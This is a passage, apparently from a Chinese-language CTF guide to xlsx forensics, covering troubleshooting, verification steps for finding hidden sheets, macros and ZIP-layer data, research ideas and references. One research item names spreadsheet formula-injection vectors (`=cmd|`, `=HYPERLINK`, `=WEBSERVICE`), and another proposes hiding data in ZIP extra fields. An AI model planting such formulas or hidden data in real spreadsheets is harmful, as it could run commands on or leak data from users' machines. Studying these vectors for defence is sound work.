| 隐藏表改了 `state` 仍打不开 | `workbook.xml.rels` 的映射被改过，指向不存在的部件 | 检查 rels 的 `Target` 与 `[Content_Types].xml` 的 Override |
| LibreOffice 转换后值变成 `#NAME?` | 公式用了 `_xlfn.` 新函数 | 升级 LibreOffice 或手工实现该函数 |
| 转换后中文乱码 | 输出 CSV 默认本地编码 | 加 `--convert-to 'csv:Text - txt - csv (StarCalc):44,34,76'`（76=UTF-8） |
| 保存后文件打不开 | openpyxl 保存丢了 `[Content_Types].xml` 或命名空间 | 尽量只改 XML 不重存；重存前备份，改完再 `unzip -t` 验证 |
| 同一单元格公式在 Excel 与 LibreOffice 结果不同 | 浮点、日期序列号 1900/1904 基准差异 | 统一在一种工具里算，并在结论里标注工具与版本 |

- 验证：`unzip -t a.xlsx` 通过（无 CRC 错误），才算解包完整、后续 grep 可信。
- 验证：`openpyxl` 读出的所有 sheet 中，`sheet_state` 为 `visible` 的数量等于 `workbook.xml` 中 `<sheet>` 数量，才算没有漏表。
- 验证：对每个候选 flag 单元格，`cell.value` 与导出 CSV 的对应单元格一致，才算「显示层与字节层」对齐。
- 验证：公式重算前后 `<v>` 变化被记录（diff），且最终值与手工按公式实现的结果一致，才算逻辑还原成功。
- 验证：`zipdetails` 显示无异常 comment/extra field，或异常内容已单独取出，才算 ZIP 层排干净。
- 验证：`olevba` 输出的宏里 `Auto_Open`/`Workbook_Open` 均已检查，才算宏层排干净。

## 进阶方向

- 写一个「遮蔽类型分类器」：输入单元格，按 `number_format`、字体色、填充色、列宽、行高、sheet 状态打分，输出它可能属于哪类隐藏，并在 30 份历史题上标定阈值。
- 定量比较 Excel 与 LibreOffice 对 `_xlfn.` 函数的支持矩阵：列出常用 20 个函数，逐个测「能算/报 #NAME?/算错」，形成可查表。
- 研究 `vbaProject.bin` 的压缩流结构：验证是否能不依赖 olevba 直接从 OLE 流里还原 `Module` 源码，比较两种实现的还原率。
- 复现公式注入的触发条件：在 Excel 365 与 WPS 上分别测 `=cmd|`、`=HYPERLINK`、`=WEBSERVICE`，记录哪些默认被拦、哪些需要用户点「启用」。
- 分析 ZIP extra field 的容量与可用性：构造一个在 extra field 里藏 1KB 数据的 xlsx，验证 Excel 打开是否报错、`unzip -l` 是否显示。
- 研究 `calcChain` 缺失对重算顺序的影响：构造有循环依赖的表，分别在有无 `calcChain.xml` 时观察 Excel 的迭代结果差异。
- 把「隐藏 sheet + 白色字体 + `;;;`」三类遮蔽组合成一键还原器，输入 xlsx 输出可见化副本 + 遮蔽清单 JSON，用于比赛现场提速。

## 参考来源

- ECMA-376 Office Open XML 标准（第 1 部分：包结构与部件）：https://ecma-international.org/publications-and-standards/standards/ecma-376/ （访问于 2026-12-13）
- Microsoft Open XML SDK 文档（SpreadsheetML 元素参考）：https://learn.microsoft.com/en-us/office/open-xml/open-xml-sdk （访问于 2026-12-13）
- openpyxl 官方文档（`data_only`、`sheet_state`、`number_format`）：https://openpyxl.readthedocs.io/ （访问于 2026-12-13）
- oletools / olevba 仓库（VBA 宏提取与反混淆）：https://github.com/decalage2/oletools （访问于 2026-12-13）
- LibreOffice 命令行参数文档（`--headless`、`--convert-to`、过滤选项）：https://help.libreoffice.org/latest/en-US/text/shared/guide/start_parameters.html （访问于 2026-12-13）
- ODF 1.3 规范（OpenDocument 表格与可见性属性）：https://docs.oasis-open.org/office/OpenDocument/v1.3/ （访问于 2026-12-13）
- msoffcrypto-tool 仓库（Office 文档加解密）：https://github.com/nolze/msoffcrypto-tool （访问于 2026-12-13）
- xlsx2csv 仓库（命令行导出参考实现）：https://github.com/dilshod/xlsx2csv （访问于 2026-12-13）
